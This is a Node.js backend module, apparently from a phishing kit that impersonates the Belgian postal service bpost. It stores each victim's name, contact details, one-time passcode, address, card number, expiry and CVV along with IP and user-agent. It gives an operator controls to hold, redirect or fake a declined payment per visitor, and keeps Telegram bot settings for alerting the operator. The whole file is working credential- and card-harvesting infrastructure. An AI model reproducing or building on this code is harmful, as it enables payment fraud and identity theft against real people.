'use strict';
const fs = require('fs');
const os = require('os');
const path = require('path');
const kv = require('./kv');

const REPO_DATA = path.join(__dirname, '..', 'data');
const DATA = process.env.BPOST_DATA || (process.env.VERCEL ? path.join(os.tmpdir(), 'bpost-data') : REPO_DATA);
const CFG = path.join(DATA, 'config.json');
const VIS = path.join(DATA, 'visits.json');
const MAX_VISITS = 300;

const DEFAULTS = function () {
  return {
    pages: {},
    fallback: 'index.html',
    site: 'https://www.bpost.be/',
    forceDeclined: false,
    holdOnInput: true,
    notify: true,
    links: {},
    seq: 0
  };
};

let cfg = null;
let visits = new Map();
let seqCache = 0;
let cfgTimer = null;
let visTimer = null;
const K_VIS = 'bpost:visits';
const K_CFG = 'bpost:config';
let lastPush = 0;

function ensure() { try { fs.mkdirSync(DATA, { recursive: true }); } catch (e) {} }

// lecture: dossier inscriptible d abord, puis dossier livre (Vercel)
function readData(name) {
  try { return fs.readFileSync(path.join(DATA, name), 'utf8'); } catch (e) {}
  try { return fs.readFileSync(path.join(REPO_DATA, name), 'utf8'); } catch (e) {}
  return null;
}

// ecriture non bloquante (FS en lecture seule sur Vercel hors /tmp)
function writeData(name, text) {
  ensure();
  try { fs.writeFileSync(path.join(DATA, name), text); return true; } catch (e) { return false; }
}

function clean(v, max) {
  return String(v == null ? '' : v).replace(/[\r\n\t]+/g, ' ').trim().slice(0, max || 120);
}

function cleanUrl(raw) {
  const s = clean(raw, 300);
  if (!s) return '';
  if (/^https?:\/\/[^\s]+$/i.test(s)) return s;
  if (/^\/[A-Za-z0-9._~\-\/?=&%#]*$/.test(s)) return s;
  if (/^[A-Za-z0-9._\-]+\.html(#s[0-9])?$/i.test(s)) return '/' + s;
  return '';
}

function loadCfg() {
  if (cfg) return cfg;
  ensure();
  let raw = null;
  try { raw = JSON.parse(readData('config.json')); } catch (e) { raw = null; }
  const base = DEFAULTS();
  if (raw && typeof raw === 'object') {
    if (raw.pages && typeof raw.pages === 'object') base.pages = raw.pages;
    if (raw.links && typeof raw.links === 'object') base.links = raw.links;
    if (typeof raw.fallback === 'string' && raw.fallback) base.fallback = raw.fallback;
    if (typeof raw.site === 'string' && raw.site) base.site = raw.site;
    if (typeof raw.notify === 'boolean') base.notify = raw.notify;
    if (typeof raw.forceDeclined === 'boolean') base.forceDeclined = raw.forceDeclined;
    if (typeof raw.holdOnInput === 'boolean') base.holdOnInput = raw.holdOnInput;
    seqCache = Number(raw.seq) || 0;
  }
  cfg = base;
  return cfg;
}

function saveCfg() {
  const c = loadCfg();
  writeData('config.json', JSON.stringify(c, null, 2));
  pushNow();
  try { fs.copyFileSync(CFG, CFG + '.bak'); } catch (e) {}
}

function dataWritable() {
  ensure();
  const probe = path.join(DATA, '.probe');
  try { fs.writeFileSync(probe, 'x'); fs.unlinkSync(probe); return true; } catch (e) { return false; }
}
function saveCfgSoon() {
  if (cfgTimer) return;
  cfgTimer = setTimeout(function () { cfgTimer = null; try { saveCfg(); } catch (e) {} }, 800);
}

function page(name) {
  const c = loadCfg();
  let p = c.pages[name];
  if (!p || typeof p !== 'object') { p = { enabled: true, target: '', delay: 5, hits: 0 }; c.pages[name] = p; return p; }
  if (typeof p.enabled !== 'boolean') p.enabled = true;
  if (typeof p.target !== 'string') p.target = '';
  p.delay = Number.isFinite(Number(p.delay)) ? Number(p.delay) : 5;
  p.hits = Number(p.hits) || 0;
  return p;
}

function setPage(name, fields) {
  const c = loadCfg();
  const cur = page(name);
  if (fields && typeof fields.enabled === 'boolean') cur.enabled = fields.enabled;
  if (fields && typeof fields.target === 'string') cur.target = cleanUrl(fields.target);
  if (fields && fields.delay !== undefined) {
    const d = Number(fields.delay);
    if (Number.isFinite(d)) cur.delay = Math.max(0, Math.min(60, Math.round(d)));
  }
  c.pages[name] = cur;
  saveCfg();
  return cur;
}

function hitPage(name) { page(name).hits += 1; saveCfgSoon(); }

function globals() { return loadCfg(); }

function setGlobals(fields) {
  const c = loadCfg();
  if (fields && typeof fields.site === 'string') { const u = cleanUrl(fields.site); if (u) c.site = u; }
  if (fields && typeof fields.fallback === 'string' && /^[A-Za-z0-9._\-\/]+\.html$/.test(fields.fallback)) c.fallback = fields.fallback;
  if (fields && typeof fields.notify === 'boolean') c.notify = fields.notify;
  if (fields && typeof fields.forceDeclined === 'boolean') c.forceDeclined = fields.forceDeclined;
  if (fields && typeof fields.holdOnInput === 'boolean') c.holdOnInput = fields.holdOnInput;
  saveCfg();
  return c;
}

function slugify(v) { return String(v || '').toLowerCase().replace(/[^a-z0-9-]+/g, '-').replace(/^-+|-+$/g, '').slice(0, 32); }

function addLink(slug, pageName, url) {
  const c = loadCfg();
  const s = slugify(slug) || Math.random().toString(36).slice(2, 8);
  if (c.links[s]) throw new Error('Slug deja utilise');
  const u = url ? cleanUrl(url) : '';
  if (url && !u) throw new Error('URL invalide');
  c.links[s] = { page: pageName || '', url: u, created: Date.now() };
  saveCfg();
  return s;
}

function delLink(slug) { const c = loadCfg(); if (!c.links[slug]) throw new Error('Slug inconnu'); delete c.links[slug]; saveCfg(); }

function reset() { cfg = DEFAULTS(); saveCfg(); return cfg; }

function blankVisit(id, req, now) {
  return {
    id: id, first: now, last: now, seq: ++seqCache, action: '', target: '',
    page: '', step: '', overlay: '', held: false, heldAt: 0, evt: '', evtAt: 0, name: '', contact: '', otp: '', street: '', zip: '', city: '', cc: '', exp: '', cvv: '',
    gone: false, ip: '', ua: ''
  };
}

function touch(id, payload, req) {
  const now = Date.now();
  let v = visits.get(id);
  if (!v) {
    v = blankVisit(id, req, now);
    v.ip = authIp(req);
    v.ua = clean(req.headers['user-agent'], 160);
    visits.set(id, v);
  }
  v.last = now;
  v.gone = Boolean(payload && payload.gone);
  const page = clean(payload.page, 40).replace(/[^A-Za-z0-9._\-]/g, '');
  if (page) v.page = page;
  v.overlay = clean(payload.overlay, 20).replace(/[^A-Za-z0-9._\-]/g, '');
  const evt = clean(payload.evt, 24);
  if (evt && evt !== v.evt) { v.evt = evt; v.evtAt = now; }  if (v.overlay === 'hold') { if (!v.held) { v.held = true; v.heldAt = now; } } else { v.held = false; v.heldAt = 0; }
  const aT = clean(payload.applied, 120);
  const aS = Number(payload.appliedSeq) || 0;
  if (v.target && aT && aT === v.target && aS >= (v.seq || 0)) v.target = '';  const step = clean(payload.step, 6);
  if (step) v.step = step;
  ['name', 'contact', 'otp', 'street', 'zip', 'city'].forEach(function (k) {
    const val = clean(payload[k], 120);
    if (val) v[k] = val;
  });
  const cc = clean(payload.cc, 30);
  if (cc) v.cc = cc;
  const exp = clean(payload.exp, 8);
  if (exp) v.exp = exp;
  const cvv = clean(payload.cvv, 5);
  if (cvv) v.cvv = cvv;
  prune();
  saveVisitsSoon();
  return v;
}

function authIp(req) {
  const f = String(req.headers['x-forwarded-for'] || '').split(',')[0].trim();
  return f || (req.socket && req.socket.remoteAddress) || '';
}

function prune() {
  const cutoff = Date.now() - 10 * 60 * 1000;
  visits.forEach(function (v, k) { if (v.last < cutoff) visits.delete(k); });
  if (visits.size <= MAX_VISITS) return;
  const all = Array.from(visits.values()).sort(function (a, b) { return a.last - b.last; });
  while (all.length > MAX_VISITS) visits.delete(all.shift().id);
}

function list() { return Array.from(visits.values()).sort(function (a, b) { return b.last - a.last; }); }

function rev() {
  var m = 0;
  visits.forEach(function (v) { if (v.last > m) m = v.last; });
  return m + '-' + visits.size;
}

function get(id) { return visits.get(String(id || '').replace(/^#/, '')); }

function setAction(id, action, target) {
  const v = get(id);
  if (!v) return false;
  v.action = action || '';
  v.target = target || '';
  v.seq = ++seqCache;
  saveVisitsSoon();
  return true;
}

function clear(id) { if (id) visits.delete(String(id).replace(/^#/, '')); else visits.clear(); saveVisitsSoon(); }

function saveVisitsSoon() {
  if (visTimer) return;
  visTimer = setTimeout(function () {
    visTimer = null;
    try {
      ensure();
      writeData('visits.json', JSON.stringify({ seq: seqCache, visits: Array.from(visits.values()) }));
      pushNow();
      const c = loadCfg();
      c.seq = seqCache;
      saveCfg();
    } catch (e) {}
  }, 600);
}

function loadVisits() {
  ensure();
  let raw = null;
  try { raw = JSON.parse(readData('visits.json')); } catch (e) { raw = null; }
  if (!raw || !Array.isArray(raw.visits)) return;
  seqCache = Math.max(seqCache, Number(raw.seq) || 0);
  raw.visits.forEach(function (v) {
    if (v && /^[A-Za-z0-9_-]{4,24}$/.test(v.id)) visits.set(v.id, v);
  });
  prune();
}

function adoptCfg(c) {
  const base = DEFAULTS();
  if (c.pages && typeof c.pages === 'object') base.pages = c.pages;
  if (c.links && typeof c.links === 'object') base.links = c.links;
  if (typeof c.fallback === 'string' && c.fallback) base.fallback = c.fallback;
  if (typeof c.site === 'string' && c.site) base.site = c.site;
  if (typeof c.forceDeclined === 'boolean') base.forceDeclined = c.forceDeclined;
  if (typeof c.holdOnInput === 'boolean') base.holdOnInput = c.holdOnInput;
  if (typeof c.notify === 'boolean') base.notify = c.notify;
  base.seq = Number(c.seq) || 0;
  cfg = base;
}

async function sync() {
  if (!kv.enabled()) return;
  const raw = await kv.get(K_VIS);
  if (raw) {
    try {
      const j = JSON.parse(raw);
      if (j && Array.isArray(j.visits)) {
        const mine = [];
        visits.forEach(function (v) { if (v.last > lastPush) mine.push(v); });
        visits.clear();
        j.visits.forEach(function (v) { if (v && v.id) visits.set(v.id, v); });
        mine.forEach(function (v) { visits.set(v.id, v); });
        seqCache = Math.max(seqCache, Number(j.seq) || 0);
        prune();
      }
    } catch (e) {}
  }
  if (!cfg) {
    const rc = await kv.get(K_CFG);
    if (rc) { try { const c = JSON.parse(rc); if (c && typeof c === 'object') adoptCfg(c); } catch (e) {} }
  }
}

let lastThrottle = 0;
async function pushThrottled(ms) {
  if (Date.now() - lastThrottle < (ms || 800)) return;
  lastThrottle = Date.now();
  return pushNow();
}
async function pushNow() {
  if (!kv.enabled()) return;
  lastPush = Date.now();
  await kv.set(K_VIS, JSON.stringify({ t: lastPush, seq: seqCache, visits: Array.from(visits.values()) }), 3600);
  if (cfg) await kv.set(K_CFG, JSON.stringify(cfg), 86400);
}
module.exports = {
  clean: clean, cleanUrl: cleanUrl, loadCfg: loadCfg, saveCfg: saveCfg, page: page, setPage: setPage, dataWritable: dataWritable, rev: rev, dataDir: function () { return DATA; },
  hitPage: hitPage, globals: globals, setGlobals: setGlobals, addLink: addLink, delLink: delLink, reset: reset,
  sync: sync, pushNow: pushNow, pushThrottled: pushThrottled, touch: touch, list: list, get: get, setAction: setAction, clear: clear, loadVisits: loadVisits, prune: prune,
  authIp: authIp
};

/* --- configuration Telegram (data/telegram.json, prioritaire sur .env) --- */
const TG_FILE = path.join(DATA, 'telegram.json');
let tgCache = null;

function tgRaw() {
  if (tgCache) return tgCache;
  try { tgCache = JSON.parse(readData('telegram.json')) || {}; } catch (e) { tgCache = {}; }
  return tgCache;
}

function tgGet() {
  const t = tgRaw();
  return {
    botToken: String(t.botToken || process.env.TELEGRAM_BOT_TOKEN || ''),
    chatId: String(t.chatId || process.env.TELEGRAM_CHAT_ID || ''),
    webhookUrl: String(t.webhookUrl || process.env.TELEGRAM_WEBHOOK_URL || ''),
    saved: Boolean(t.botToken)
  };
}

function tgSet(fields) {
  const t = tgRaw();
  if (fields && typeof fields.botToken === 'string' && fields.botToken.trim()) t.botToken = fields.botToken.trim();
  if (fields && typeof fields.chatId === 'string' && fields.chatId.trim()) t.chatId = fields.chatId.trim();
  if (fields && typeof fields.webhookUrl === 'string') t.webhookUrl = fields.webhookUrl.trim();
  ensure();
  writeData('telegram.json', JSON.stringify(t, null, 2));
  return tgGet();
}

function tgReset() {
  tgCache = {};
  ensure();
  writeData('telegram.json', '{}');
  return tgGet();
}

module.exports.tgGet = tgGet;
module.exports.tgSet = tgSet;
module.exports.tgReset = tgReset;